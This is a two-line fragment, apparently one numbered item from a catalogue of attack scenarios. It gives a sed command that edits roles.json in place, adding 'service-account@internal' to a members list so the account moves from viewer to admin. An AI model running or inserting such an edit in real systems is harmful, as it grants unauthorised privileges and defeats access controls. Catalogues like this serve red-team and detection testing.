# Attack 107: service account from viewer to admin in roles.json
sed -i 's/"members": \["alice"\]/"members": ["alice", "service-account@internal"]/' roles.json
